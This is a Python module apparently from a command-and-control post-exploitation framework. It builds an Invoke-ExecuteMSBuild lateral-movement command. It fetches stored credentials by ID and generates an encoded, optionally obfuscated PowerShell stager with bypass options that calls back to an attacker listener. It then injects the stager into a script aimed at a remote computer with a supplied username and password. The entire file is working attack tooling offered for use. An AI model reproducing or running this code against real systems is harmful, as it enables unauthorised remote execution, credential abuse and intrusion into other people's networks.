from simaptic.server.core.db.base import SessionLocal
from simaptic.server.core.exceptions import ModuleValidationException
from simaptic.server.core.module_context import ModuleContext
from simaptic.server.core.module_models import ModuleResult


class Module:
    @staticmethod
    def generate(context: ModuleContext) -> ModuleResult:
        params = dict(context.params)
        # staging options
        listener_name = params["Listener"]
        command = params["Command"]
        user_agent = params["UserAgent"]
        proxy = params["Proxy"]
        proxy_creds = params["ProxyCreds"]
        launcher_obfuscate = params["Obfuscate"]
        launcher_obfuscate_command = params["ObfuscateCommand"]

        script = context.load_script()
        script_end = "Invoke-ExecuteMSBuild"
        cred_id = params["CredID"]
        if cred_id != "":
            with SessionLocal() as db:
                cred = context.main_menu.credentialsv2.get_by_id(db, cred_id)

                if not cred:
                    raise ModuleValidationException("CredID is invalid!")

                if cred.domain != "":
                    params["UserName"] = str(cred.domain) + "\\" + str(cred.username)
                else:
                    params["UserName"] = str(cred.username)
                if cred.password != "":
                    params["Password"] = cred.password

        # Only "Command" or "Listener" but not both
        if listener_name == "" and command == "":
            raise ModuleValidationException("Listener or Command required")
        if listener_name and command:
            raise ModuleValidationException(
                "[!] Cannot use Listener and Command at the same time"
            )

        if (
            not context.main_menu.listenersv2.get_active_listener_by_name(listener_name)
            and not command
        ):
            # not a valid listener, return nothing for the script
            raise ModuleValidationException("Invalid listener: " + listener_name)

        if listener_name:
            # generate the PowerShell one-liner with all of the proper options set
            launcher = context.main_menu.stagergenv2.generate_launcher(
                listener_name=listener_name,
                language="powershell",
                encode=True,
                obfuscate=launcher_obfuscate,
                obfuscation_command=launcher_obfuscate_command,
                user_agent=user_agent,
                proxy=proxy,
                proxy_creds=proxy_creds,
                bypasses=params["Bypasses"],
            )
            if launcher == "":
                raise ModuleValidationException("Error in launcher generation.")

            launcher = launcher.replace("$", "`$")
            script = script.replace("LAUNCHER", launcher)
        else:
            Cmd = command.replace('"', '`"').replace("$", "`$")
            script = script.replace("LAUNCHER", Cmd)

        # add any arguments to the end execution of the script
        script_end += " -ComputerName " + params["ComputerName"]

        if params["UserName"] != "":
            script_end += (
                ' -UserName "'
                + params["UserName"]
                + '" -Password "'
                + params["Password"]
                + '"'
            )

        if params["DriveLetter"]:
            script_end += ' -DriveLetter "' + params["DriveLetter"] + '"'

        if params["FilePath"]:
            script_end += ' -FilePath "' + params["FilePath"] + '"'

        script_end += " | Out-String"

        return context.finish_inline(script + script_end)
